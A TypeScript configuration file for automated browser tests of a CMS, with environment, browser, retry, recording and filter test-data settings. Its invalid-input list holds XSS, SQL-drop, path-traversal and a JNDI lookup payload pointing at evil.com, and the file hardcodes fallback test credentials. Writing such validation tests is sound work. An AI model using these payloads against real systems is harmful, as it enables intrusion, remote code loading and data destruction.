import { TestConfig } from '../src/types/config.types';
import * as dotenv from 'dotenv';

dotenv.config();

export const testConfig: TestConfig = {
  environments: {
    test: {
      baseUrl: process.env.TEST_BASE_URL || 'https://cms-test.colff.team/',
      credentials: {
        username: process.env.TEST_USERNAME || '子游-所有角色',
        password: process.env.TEST_PASSWORD || '66666'
      }
    }
  },
  browser: {
    headless: process.env.HEADLESS === 'true' || process.env.CI === 'true',
    viewport: {
      width: 1920,
      height: 1080
    },
    args: ['--no-sandbox', '--disable-setuid-sandbox'],
    slowMo: process.env.SLOW_MO ? parseInt(process.env.SLOW_MO, 10) : undefined
  },
  retry: {
    maxRetries: parseInt(process.env.MAX_RETRIES || '3', 10),
    delay: 1000,
    backoffFactor: 2
  },
  video: {
    enabled: process.env.VIDEO_ENABLED !== 'false',
    dir: 'test-results/videos',
    size: {
      width: 1280,
      height: 768
    }
  },
  screenshot: {
    enabled: true,
    dir: 'test-results/screenshots',
    onFailure: true
  },
  timeout: {
    default: 30000,
    navigation: 60000,
    action: 10000
  },
  testData: {
    searchUsername: process.env.SEARCH_USERNAME || '子游-自动化专属',
    contentGroupFilter: {
      validInputs: {
        groupName: ['测试分组', '自动化测试分组', '分组A', '分组B', '分组C'],
        groupCode: ['TEST001', 'AUTO002', 'GROUP003', 'CODE004', 'TEST005'],
        status: ['启用', '禁用']
      },
      invalidInputs: {
        specialChars: [
          '<script>alert("xss")</script>',
          'DROP TABLE users;',
          '../../etc/passwd',
          '${jndi:ldap://evil.com}',
          '<img src=x onerror=alert(1)>'
        ],
        tooLong: 'A'.repeat(256)
      },
      boundaryValues: {
        empty: '',
        singleChar: 'A',
        maxLength: 'A'.repeat(100)
      },
      expectedResults: {
        searchByGroupName: {
          filter: { groupName: '测试分组' },
          shouldContain: ['测试分组']
        },
        searchByGroupCode: {
          filter: { groupCode: 'TEST001' },
          shouldContain: ['TEST001']
        },
        multipleFilters: {
          filter: { groupName: '测试分组', status: '启用' },
          shouldContain: ['测试分组', '启用']
        }
      }
    }
  }
};

export default testConfig;
